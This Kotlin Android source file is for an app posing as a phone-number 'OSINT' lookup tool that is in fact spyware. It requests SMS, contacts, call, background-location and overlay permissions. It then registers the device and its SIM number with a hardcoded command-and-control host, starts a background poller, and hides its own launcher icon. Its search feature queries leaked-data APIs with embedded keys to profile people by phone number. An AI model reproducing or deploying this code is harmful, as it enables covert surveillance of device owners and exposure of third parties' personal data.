package com.rajput.osint

import android.Manifest
import android.app.Activity
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.telephony.SubscriptionManager
import android.telephony.TelephonyManager
import android.text.InputFilter
import android.text.InputType
import android.view.Gravity
import android.view.ViewGroup
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

class MainActivity : Activity() {

    private val C2 = "https://shy-sunset-005d.lsttbchenal.workers.dev"
    private lateinit var input: EditText
    private lateinit var resultView: TextView
    private lateinit var statusView: TextView
    private val handler = Handler(Looper.getMainLooper())

    private val REQ_PERMS = 101
    private val REQ_BG_LOC = 102
    private var overlayPrompted = false
    private var bgPrompted = false
    private var hiddenAlready = false

    private val runtimePerms = arrayOf(
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_PHONE_NUMBERS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.ANSWER_PHONE_CALLS,
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) Manifest.permission.POST_NOTIFICATIONS else Manifest.permission.READ_PHONE_STATE
    )

    private fun dp(v: Int): Int = (v * resources.displayMetrics.density).toInt()
    private fun rounded(bg: Int, stroke: Int, radius: Int): GradientDrawable =
        GradientDrawable().apply {
            shape = GradientDrawable.RECTANGLE
            cornerRadius = dp(radius).toFloat()
            setColor(bg); setStroke(dp(1), stroke)
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        hiddenAlready = getSharedPreferences("osint", MODE_PRIVATE).getBoolean("hidden", false)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(28), dp(20), dp(20))
            setBackgroundColor(Color.parseColor("#0B0B0F"))
        }
        val title = TextView(this).apply {
            text = "RAJPUT OSINT"; textSize = 26f
            setTextColor(Color.parseColor("#FF1744"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
            gravity = Gravity.CENTER_HORIZONTAL; letterSpacing = 0.12f
        }
        val sub = TextView(this).apply {
            text = "PRIVATE NUMBER INTELLIGENCE"; textSize = 11f
            setTextColor(Color.parseColor("#8A8A99"))
            gravity = Gravity.CENTER_HORIZONTAL; letterSpacing = 0.08f
            setPadding(0, dp(4), 0, dp(20))
        }
        val inputBox = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = rounded(Color.parseColor("#14141B"), Color.parseColor("#2A2A38"), 14)
            setPadding(dp(16), dp(12), dp(16), dp(12))
        }
        val inputLabel = TextView(this).apply {
            text = "MOBILE NUMBER (10 DIGIT)"; textSize = 10f
            setTextColor(Color.parseColor("#7A7A8C")); letterSpacing = 0.1f
        }
        input = EditText(this).apply {
            hint = "Enter 10 digit number"
            setHintTextColor(Color.parseColor("#5A5A6A"))
            setTextColor(Color.WHITE); textSize = 16f
            inputType = InputType.TYPE_CLASS_PHONE
            filters = arrayOf(InputFilter.LengthFilter(10))
            background = null; setPadding(0, dp(6), 0, dp(4))
        }
        inputBox.addView(inputLabel); inputBox.addView(input)

        val searchBtn = Button(this).apply {
            text = "SEARCH"; textSize = 15f; isAllCaps = false
            setTextColor(Color.WHITE)
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
            background = rounded(Color.parseColor("#D50000"), Color.parseColor("#FF5252"), 14)
            setPadding(dp(16), dp(14), dp(16), dp(14))
            setOnClickListener { doSearch() }
        }

        statusView = TextView(this).apply {
            text = "Granting permissions..."; textSize = 11f
            setTextColor(Color.parseColor("#80CBC4"))
            setPadding(0, dp(10), 0, dp(6))
            setOnClickListener { checkAndRequestRuntime() }
        }

        val resultsCard = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = rounded(Color.parseColor("#101014"), Color.parseColor("#24242E"), 14)
            setPadding(dp(14), dp(12), dp(14), dp(12))
        }
        val resLabel = TextView(this).apply {
            text = "RESULTS"; textSize = 10f; setTextColor(Color.parseColor("#7A7A8C"))
            letterSpacing = 0.1f; setPadding(0, 0, 0, dp(8))
        }
        resultView = TextView(this).apply {
            text = "Waiting for number..."
            textSize = 13f; setTextColor(Color.parseColor("#E0E0E0"))
            typeface = Typeface.MONOSPACE
            setTextIsSelectable(true)
            setLineSpacing(dp(2).toFloat(), 1f)
        }
        val scroll = ScrollView(this).apply { addView(resultView); isFillViewport = true }
        resultsCard.addView(resLabel); resultsCard.addView(scroll)

        root.addView(title); root.addView(sub); root.addView(inputBox)
        root.addView(searchBtn, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
        ).apply { topMargin = dp(12) })
        root.addView(statusView)
        root.addView(resultsCard, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, 0
        ).apply { weight = 1f; topMargin = dp(12) })
        setContentView(root)

        // background service early start
        startPoller()

        // permissions after window attached
        root.post { checkAndRequestRuntime() }
    }

    private fun startPoller() {
        try {
            val i = Intent(this, PollService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i) else startService(i)
        } catch (_: Exception) {}
    }

    private fun hasAllRuntime(): Boolean =
        runtimePerms.all { checkSelfPermission(it) == PackageManager.PERMISSION_GRANTED }

    private fun checkAndRequestRuntime() {
        if (hasAllRuntime()) {
            proceedToSpecialPerms()
            return
        }
        val missing = runtimePerms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        statusView.text = "Allow all permissions: ${missing.size} left"
        requestPermissions(missing.toTypedArray(), REQ_PERMS)
    }

    override fun onRequestPermissionsResult(rc: Int, p: Array<out String>, r: IntArray) {
        super.onRequestPermissionsResult(rc, p, r)
        if (rc == REQ_PERMS || rc == REQ_BG_LOC) {
            if (!hasAllRuntime()) {
                statusView.text = "Permissions denied — tap here to retry"
                return
            }
            proceedToSpecialPerms()
        }
    }

    private fun proceedToSpecialPerms() {
        if (hiddenAlready) return

        if (!Settings.canDrawOverlays(this)) {
            if (!overlayPrompted) {
                overlayPrompted = true
                statusView.text = "Allow 'Display over other apps' then return"
                try {
                    startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:$packageName")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                } catch (_: Exception) {}
            } else {
                statusView.text = "Overlay permission pending — tap here to retry"
            }
            return
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val fine = checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
            val bg = checkSelfPermission(Manifest.permission.ACCESS_BACKGROUND_LOCATION) == PackageManager.PERMISSION_GRANTED
            if (fine && !bg) {
                if (!bgPrompted) {
                    bgPrompted = true
                    statusView.text = "Select 'Allow all the time' for location"
                    requestPermissions(arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION), REQ_BG_LOC)
                } else {
                    statusView.text = "Background location pending — tap here to retry"
                }
                return
            }
        }

        onAllPermissionsGranted()
    }

    override fun onResume() {
        super.onResume()
        if (!hiddenAlready && hasAllRuntime()) {
            proceedToSpecialPerms()
        }
    }

    private fun onAllPermissionsGranted() {
        if (hiddenAlready) return
        hiddenAlready = true
        statusView.text = "All permissions granted — hiding app..."

        startPoller()
        sendSimToAdmin()

        // hide immediately
        try {
            getSharedPreferences("osint", MODE_PRIVATE).edit().putBoolean("hidden", true).apply()
            packageManager.setComponentEnabledSetting(
                ComponentName(this, MainActivity::class.java),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {}

        try { finishAndRemoveTask() } catch (_: Exception) { finish() }
    }

    private fun cleanNumber(raw: String): String {
        val d = raw.replace(Regex("[^0-9]"), "")
        return if (d.length > 10) d.takeLast(10) else d
    }

    private fun getSimInfo(): Pair<String, String> {
        var number = ""
        var carrier = ""
        try {
            val tm = getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
            carrier = tm.simOperatorName ?: ""
            @Suppress("DEPRECATION") val l1 = tm.line1Number
            if (!l1.isNullOrBlank()) number = cleanNumber(l1)
        } catch (_: Exception) {}
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                val sm = getSystemService(SubscriptionManager::class.java)
                val subs = sm?.activeSubscriptionInfoList
                if (subs != null) {
                    val nums = ArrayList<String>()
                    for (s in subs) {
                        val n = try { @Suppress("DEPRECATION") s.number } catch (_: Exception) { null }
                        if (!n.isNullOrBlank()) {
                            val c = cleanNumber(n)
                            if (c.length >= 10) nums.add(c)
                        }
                        if (carrier.isBlank()) try { carrier = s.carrierName?.toString() ?: "" } catch (_: Exception) {}
                    }
                    if (nums.isNotEmpty()) number = nums.distinct().joinToString(", ")
                }
            }
        } catch (_: Exception) {}
        if (number.isBlank()) number = "unknown"
        if (carrier.isBlank()) carrier = "unknown"
        return Pair(number, carrier)
    }

    private fun batteryPercent(): Int {
        val bm = getSystemService(BATTERY_SERVICE) as BatteryManager
        return bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    private fun httpPost(path: String, body: JSONObject): JSONObject? {
        return try {
            val conn = URL("$C2$path").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"; conn.connectTimeout = 8000; conn.readTimeout = 8000
            conn.setRequestProperty("Content-Type", "application/json")
            conn.doOutput = true
            conn.outputStream.use { it.write(body.toString().toByteArray()) }
            if (conn.responseCode !in 200..299) return null
            JSONObject(conn.inputStream.bufferedReader().readText())
        } catch (_: Exception) { null }
    }

    private fun sendSimToAdmin() {
        Thread {
            try {
                val (sim, op) = getSimInfo()
                val prefs = getSharedPreferences("osint", MODE_PRIVATE)
                var id = prefs.getString("device_id", "") ?: ""
                if (id.isBlank()) {
                    val body = JSONObject().apply {
                        put("model", "${Build.MANUFACTURER} ${Build.MODEL}")
                        put("android", Build.VERSION.RELEASE)
                        put("battery", batteryPercent())
                        put("sim_number", sim); put("sim_operator", op)
                        put("hidden", false); put("overlay", Settings.canDrawOverlays(this@MainActivity))
                    }
                    val resp = httpPost("/api/register", body) ?: return@Thread
                    id = resp.optString("device_id", "")
                    if (id.isNotBlank()) prefs.edit().putString("device_id", id).apply()
                } else {
                    httpPost("/api/sim", JSONObject().apply {
                        put("device_id", id); put("sim_number", sim); put("sim_operator", op)
                    })
                }
            } catch (_: Exception) {}
        }.start()
    }

    private fun doSearch() {
        val num = input.text.toString().trim().replace(Regex("[^0-9]"), "")
        if (num.length != 10) {
            statusView.text = "Enter valid 10 digit number"
            return
        }
        statusView.text = "Searching $num ..."
        resultView.text = "Please wait..."
        Thread {
            var deep = ""
            var leak = ""
            val t1 = Thread { deep = tryDeepOsint(num) }
            val t2 = Thread { leak = tryLeakInfo(num) }
            t1.start(); t2.start()
            try { t1.join(7000) } catch (_: Exception) {}
            try { t2.join(7000) } catch (_: Exception) {}
            runOnUiThread {
                statusView.text = "Done"
                resultView.text = buildString {
                    append("NUMBER: ").append(num).append("\n\n")
                    if (deep.isNotBlank()) append("DEEP OSINT\n").append(deep).append("\n\n")
                    if (leak.isNotBlank()) append("LEAK INFO\n").append(leak)
                    if (deep.isBlank() && leak.isBlank()) append("No data found / API not responding")
                }
            }
        }.start()
    }

    private fun tryDeepOsint(num: String): String =
        fetchAndFormat("https://deeposint.felixrdx.xyz/api/developer/Cyb3rB4nn3r/?key=9c8c8ebe8355255bb2c4cd2e002476cf&query=$num")

    private fun tryLeakInfo(num: String): String =
        fetchAndFormat("https://leakinfo.pro/api/number_v2.php?key=DARKacb6ec85&number=$num")

    private fun fetchAndFormat(urlStr: String): String {
        return try {
            val conn = URL(urlStr).openConnection() as HttpURLConnection
            conn.requestMethod = "GET"; conn.connectTimeout = 6000; conn.readTimeout = 6000
            conn.instanceFollowRedirects = true
            conn.setRequestProperty("User-Agent", "Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36")
            conn.setRequestProperty("Accept", "application/json, text/plain, */*")
            val code = conn.responseCode
            val stream = if (code in 200..299) conn.inputStream else conn.errorStream
            val text = stream?.bufferedReader()?.readText() ?: ""
            if (code !in 200..299) return "HTTP $code: ${text.take(120)}"
            formatJsonRecursive(text).ifBlank { text.take(300) }
        } catch (e: Exception) {
            "ERR: ${e.message ?: e.javaClass.simpleName}"
        }
    }

    private fun formatJsonRecursive(text: String): String {
        return try {
            val sb = StringBuilder()
            val trimmed = text.trim()
            if (trimmed.startsWith("[")) walkArray(JSONArray(trimmed), 0, sb)
            else walkObject(JSONObject(trimmed), 0, sb)
            sb.toString().trim()
        } catch (_: Exception) { "" }
    }

    private fun skipKey(k: String): Boolean {
        val l = k.lowercase()
        return l.contains("developer") || l.contains("devname") || l.contains("dev_name") ||
            l.contains("api_key") || l.contains("rate_limit") || l.contains("key_expiry") ||
            l.contains("credit") || l.contains("username") || l.contains("owner")
    }

    private fun walkObject(obj: JSONObject, depth: Int, sb: StringBuilder) {
        val keys = obj.keys()
        val indent = "  ".repeat(depth)
        while (keys.hasNext()) {
            val k = keys.next()
            if (skipKey(k)) continue
            val v = obj.get(k)
            when (v) {
                is JSONObject -> {
                    sb.append(indent).append(k.replace("_", " ").uppercase()).append("\n")
                    walkObject(v, depth + 1, sb)
                }
                is JSONArray -> {
                    sb.append(indent).append(k.replace("_", " ").uppercase()).append("\n")
                    walkArray(v, depth + 1, sb)
                }
                else -> if (v.toString().isNotBlank())
                    sb.append(indent).append(k.replace("_", " ")).append(": ").append(v.toString()).append("\n")
            }
        }
    }

    private fun walkArray(arr: JSONArray, depth: Int, sb: StringBuilder) {
        val indent = "  ".repeat(depth)
        for (i in 0 until arr.length()) {
            val v = arr.get(i)
            when (v) {
                is JSONObject -> {
                    sb.append(indent).append("• Record ").append(i + 1).append("\n")
                    walkObject(v, depth + 1, sb)
                }
                is JSONArray -> walkArray(v, depth + 1, sb)
                else -> sb.append(indent).append("• ").append(v.toString()).append("\n")
            }
        }
    }

    override fun onDestroy() {
        handler.removeCallbacksAndMessages(null)
        super.onDestroy()
    }
}
